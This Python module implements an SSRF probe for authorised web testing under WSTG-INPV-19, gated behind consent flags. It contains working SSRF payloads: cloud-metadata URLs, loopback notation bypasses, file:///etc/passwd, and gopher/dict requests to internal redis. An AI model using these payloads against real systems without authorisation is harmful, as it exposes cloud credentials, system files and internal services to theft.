"""Server-side request forgery probe for WSTG-INPV-19 step 2.

Reuses the injection engine's parameter discovery (the HAR requests forge finds plus every
parameterised GET from the crawl), then keeps only the inputs that take a URL or host - by
name (url, uri, link, image, src, dest, target, host, domain, callback, webhook, feed,
proxy, fetch, next, redirect, path, file) or because the current value already looks like a
URL or host. Into each it puts an SSRF value in place of the real one and looks for in-band
proof that the server fetched it:

  file:///etc/passwd        -> a `root:...:0:0:` line in the response
  http://169.254.169.254/   -> cloud-metadata signatures (ami-id, iam/, computeMetadata, ...)
  http://127.0.0.1 / 10.x   -> internal reach (and notation bypasses 127.1, 0x7f000001,
                               0177.0.0.1, 2130706433, [::1])

A signature that appears in the SSRF response but not in the untouched baseline is reported
as SUSPECTED-ssrf. The blind case has no in-band tell: with --oob HOST it emits payloads
that point at `<token>.HOST` and `HOST/<token>` (a unique token per run) and prints the
token, so the tester can watch their own interaction log - the probe cannot read it. The
gopher:// and dict:// scheme probes (which can poke an internal service such as redis or
memcached) are read-only PING/INFO and stay off until --agree-schemes.

Pointing a server at internal addresses is an active probe (it may reach internal services),
so the send path needs --agree. It is a Python HTTP client that reuses each request's
captured session and contacts only the host of --base; a forged *value* never changes the
connection target. The per-WSTG judge decides; a URL input that refuses internal targets is
a pass.

    wstg-ssrf --base URL [--katana DIR] [--har DIR] [--arjun DIR] (--list | --all | --request N ...)
              [--only name,name] [--oob HOST] [--agree] [--agree-schemes]
              [--pause S] [--stop-file F] [--max N]
"""
from __future__ import annotations

import argparse
import re
import secrets
import sys
import time
from dataclasses import dataclass, field
from pathlib import Path
from urllib.parse import quote, urlsplit

from . import entrypoints as ep
from . import inject as injmod
from .forge import Req, _send, _set

MAX_TARGETS = 40

_URL_NAMES = re.compile(
    r"^(url|uri|uris|urls|link|links|image|img|imageurl|src|source|dest|destination|target|"
    r"host|hostname|domain|callback|webhook|feed|rss|proxy|fetch|load|next|return|returnurl|"
    r"redirect|redirect_uri|redirecturl|continue|path|file|filename|document|page|site|"
    r"remote|endpoint|server|origin)$", re.I)
_URL_VALUE = re.compile(r"^(https?|ftp|gopher|dict|file)://|^//|^[\w.-]+\.[a-z]{2,}(/|:|$)", re.I)

# fetched-content signatures (present when the server really fetched the SSRF target)
_SIGS = {
    "file": [r"root:.*?:0:0:"],
    "aws": [r"\bami-id\b", r"instance-id", r"iam/", r"security-credentials", r"public-keys/",
            r"placement/", r"local-ipv4", r"\bami-launch-index\b"],
    "gcp": [r"computeMetadata", r"numeric-project-id", r"\battributes/\b"],
    "redis": [r"redis_version", r"\+PONG", r"^-ERR ", r"used_memory"],
}


@dataclass
class Payload:
    group: str
    value: str
    sigs: list[str]


def _payloads(oob: str | None, schemes: bool) -> list[Payload]:
    out = [
        Payload("metadata", "http://169.254.169.254/latest/meta-data/", _SIGS["aws"]),
        Payload("metadata", "http://metadata.google.internal/computeMetadata/v1/", _SIGS["gcp"]),
        Payload("metadata", "http://[fd00:ec2::254]/latest/meta-data/", _SIGS["aws"]),
        Payload("loopback", "http://127.0.0.1/", []),
        Payload("loopback", "http://localhost/", []),
        Payload("notation", "http://127.1/", []),
        Payload("notation", "http://0x7f000001/", []),
        Payload("notation", "http://0177.0.0.1/", []),
        Payload("notation", "http://2130706433/", []),
        Payload("notation", "http://[::1]/", []),
        Payload("internal", "http://10.0.0.1/", []),
        Payload("internal", "http://192.168.0.1/", []),
        Payload("internal", "http://172.16.0.1/", []),
        Payload("file", "file:///etc/passwd", _SIGS["file"]),
    ]
    if schemes:
        # read-only probes only (INFO/PING); no write commands against an internal service
        out += [
            Payload("scheme", "gopher://127.0.0.1:6379/_%0d%0aINFO%0d%0a", _SIGS["redis"]),
            Payload("scheme", "dict://127.0.0.1:6379/INFO", _SIGS["redis"]),
        ]
    if oob:
        tok = "wstgssrf" + secrets.token_hex(4)
        out += [
            Payload("oob", f"http://{tok}.{oob}/", []),
            Payload("oob", f"http://{oob}/{tok}", []),
        ]
    return out


# ---- candidate URL-taking parameters -----------------------------------------------

def candidates(base: str, katana: Path | None, har: Path | None, cap: int = MAX_TARGETS,
               only: set[str] | None = None, arjun: Path | None = None, zap: Path | None = None) -> list[tuple[Req, str]]:
    out, seen = [], set()
    for r in injmod.gather(base, katana, har, arjun, zap):
        values = dict(r.query) | dict(r.body_params)
        for name in r.names:
            if only and name.lower() not in only:
                continue
            val = values.get(name, "")
            if not (_URL_NAMES.match(name) or _URL_VALUE.match(val or "")):
                continue
            key = (r.method, r.template, name)
            if key not in seen:
                seen.add(key)
                out.append((r, name))
            if len(out) >= cap:
                return out
    return out


def _replace(r: Req, name: str, value: str) -> ep.Answer:
    """Resend r with parameter `name` set to `value` (full replacement, not appended)."""
    query, body_params = list(r.query), list(r.body_params)
    if any(n == name for n, _ in body_params):
        body_params, _ = _set(body_params, name, value)
    else:
        query, _ = _set(query, name, value)
    return _send(r, query, body_params, r.body_text, r.is_json)


def _without_payload(body: str, payload: str) -> str:
    """The body with the reflected payload removed, so a signature that is part of the
    payload itself (for example /computeMetadata/ inside the GCP metadata URL) is not matched
    against the reflection of the payload. The raw value and its URL-encoded form are removed."""
    for form in {payload, quote(payload, safe=""), quote(payload, safe=":/?=&")}:
        if form:
            body = body.replace(form, " ")
    return body


def _hit(a: ep.Answer, baseline: ep.Answer, payload: str, sigs: list[str]) -> str:
    body = _without_payload(a.body or "", payload)
    base = baseline.body or ""
    for rx in sigs:
        if re.search(rx, body, re.I | re.M) and not re.search(rx, base, re.I | re.M):
            return rx
    return ""


@dataclass
class Finding:
    request: Req
    name: str
    verdict: str                 # SUSPECTED-ssrf | clean | oob-sent | error
    detail: str
    sent: int = 0
    trace: list[str] = field(default_factory=list)   # one line per payload, so the verdict is auditable


def _blen(a: ep.Answer) -> str:
    return "no answer" if a.status is None else f"status {a.status} len {len(a.body or '')}"


def probe(r: Req, name: str, payloads: list[Payload], pause: float, should_stop) -> Finding:
    try:
        baseline = _send(r, r.query, r.body_params, r.body_text, r.is_json)
    except OSError as e:
        return Finding(r, name, "error", f"baseline failed: {e}")
    hits, oob, sent, trace = [], 0, 1, [f"baseline -> {_blen(baseline)}"]
    for p in payloads:
        if should_stop():
            break
        if pause:
            time.sleep(pause)
        try:
            a = _replace(r, name, p.value)
        except OSError as e:
            trace.append(f"{p.group} {p.value} -> send failed ({e})")
            continue
        sent += 1
        if p.group == "oob":
            oob += 1
            trace.append(f"oob {p.value} -> sent ({_blen(a)}); confirm out of band")
            continue
        if a.status is None:
            trace.append(f"{p.group} {p.value} -> no answer")
            continue
        rx = _hit(a, baseline, p.value, p.sigs)
        if rx:
            hits.append(f"{p.group} {p.value} -> matched /{rx}/")
            trace.append(f"{p.group} {p.value} -> {_blen(a)} MATCHED /{rx}/")
        else:
            why = "no signature to match" if not p.sigs else "no fetched-content signature"
            trace.append(f"{p.group} {p.value} -> {_blen(a)} ({why})")
    if hits:
        return Finding(r, name, "SUSPECTED-ssrf", "; ".join(hits[:4]), sent, trace)
    if oob and not hits:
        return Finding(r, name, "oob-sent", f"{oob} OOB payload(s) sent; watch your interaction log", sent, trace)
    return Finding(r, name, "clean", "no fetched-content signature came back", sent, trace)


# ---- CLI ---------------------------------------------------------------------------

def run(args) -> int:
    base = args.base.rstrip("/")
    host = (urlsplit(base).hostname or "").lower()
    only = {n.strip().lower() for n in args.only.split(",")} if args.only else None
    cands = candidates(base, Path(args.katana) if args.katana else None,
                       Path(args.har) if args.har else None, args.max, only,
                       Path(args.arjun) if args.arjun else None,
                       Path(args.zap) if getattr(args, "zap", None) else None)
    payloads = _payloads(args.oob, args.agree_schemes)
    tok = next((p.value for p in payloads if p.group == "oob"), "")
    token = re.search(r"wstgssrf[0-9a-f]+", tok)

    print(f"# SSRF probe (WSTG-INPV-19) on {host}; {len(cands)} URL/host input(s) x "
          f"{len([p for p in payloads if p.group != 'oob'])} in-band payloads"
          + (f" + OOB to {args.oob}" if args.oob else "")
          + ("; gopher/dict schemes on" if args.agree_schemes else "; schemes off (--agree-schemes)"))
    if token:
        print(f"# OOB token: {token.group(0)} - grep your interaction log for it (the probe cannot read it)")

    if args.list:
        for i, (r, name) in enumerate(cands, 1):
            print(f"{i}\t{r.method}\t{r.template}\t{name}")
        if not cands:
            print("(no URL/host-taking parameter found in the crawl/HAR)")
        return 0

    chosen = set(range(1, len(cands) + 1)) if args.all else set(args.request)
    if args.all and not chosen:
        print("\n# nothing to probe: no candidate found in the crawl/HAR (see --list).", flush=True)
        return 0
    if not chosen:
        print("give --request N (repeatable) or --all (see --list)", file=sys.stderr)
        return 2
    if any(not 1 <= n <= len(cands) for n in chosen):
        print(f"--request out of range 1..{len(cands)} (run --list)", file=sys.stderr)
        return 2
    if not args.agree:
        print("this points the server at internal/metadata targets; pass --agree", file=sys.stderr)
        return 2

    stop = Path(args.stop_file) if args.stop_file else None

    def should_stop() -> bool:
        return bool(stop and stop.is_file())

    suspected = answered = 0
    for pos, n in enumerate(sorted(chosen), 1):
        if should_stop():
            print(f"\n# stopped: {pos - 1}/{len(chosen)} done.", flush=True)
            break
        r, name = cands[n - 1]
        if args.pause and pos > 1:
            time.sleep(args.pause)
        f = probe(r, name, payloads, args.pause, should_stop)
        print(f"\n[{pos}/{len(chosen)}] #{n} {r.method} {r.template} ({name})", flush=True)
        if f.verdict != "error":
            answered += 1
        if f.verdict == "SUSPECTED-ssrf":
            suspected += 1
        print(f"    => {f.verdict}: {f.detail} [{f.sent} requests]", flush=True)
        for line in f.trace:                # the sent payloads and their responses, so a reviewer can check the verdict
            print(f"      {line}", flush=True)

    if chosen and not answered:
        print(f"no request to {host} got an answer; check the scope and collect again", file=sys.stderr)
        return 4
    print(f"\n# verdict: {suspected} in-band SSRF lead(s). Check the OOB interaction log by hand for the "
          "blind case; the WSTG-INPV-19 judge decides. A URL input that refuses internal targets is a pass.")
    return 0


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(prog="wstg-ssrf", description=__doc__.split("\n\n")[0])
    ap.add_argument("--base", required=True, help="base URL of the target (the only host contacted)")
    ap.add_argument("--katana", help="katana-crawl evidence version folder")
    ap.add_argument("--har", help="har-browse evidence version folder")
    ap.add_argument("--arjun", help="hidden-params evidence version folder (optional): Arjun\'s hidden parameters")
    ap.add_argument("--zap", help="zap-report evidence version folder (optional): the requests ZAP found")
    ap.add_argument("--list", action="store_true", help="list the URL/host inputs, send nothing")
    ap.add_argument("--request", type=int, action="append", default=[], metavar="N",
                    help="1-based input to probe (repeatable; see --list)")
    ap.add_argument("--all", action="store_true", help="probe every URL/host input")
    ap.add_argument("--only", help="comma-separated parameter names to keep")
    ap.add_argument("--oob", metavar="HOST", help="your out-of-band callback host (emits token payloads)")
    ap.add_argument("--max", type=int, default=MAX_TARGETS, help="URL/host inputs at most")
    ap.add_argument("--pause", type=float, default=0, help="seconds between requests")
    ap.add_argument("--stop-file", help="stop gracefully as soon as this file exists")
    ap.add_argument("--agree", action="store_true", help="confirm the owner agreed (points the server at internal targets)")
    ap.add_argument("--agree-schemes", action="store_true", help="also try read-only gopher:// and dict:// probes")
    return run(ap.parse_args(argv))


if __name__ == "__main__":
    raise SystemExit(main())
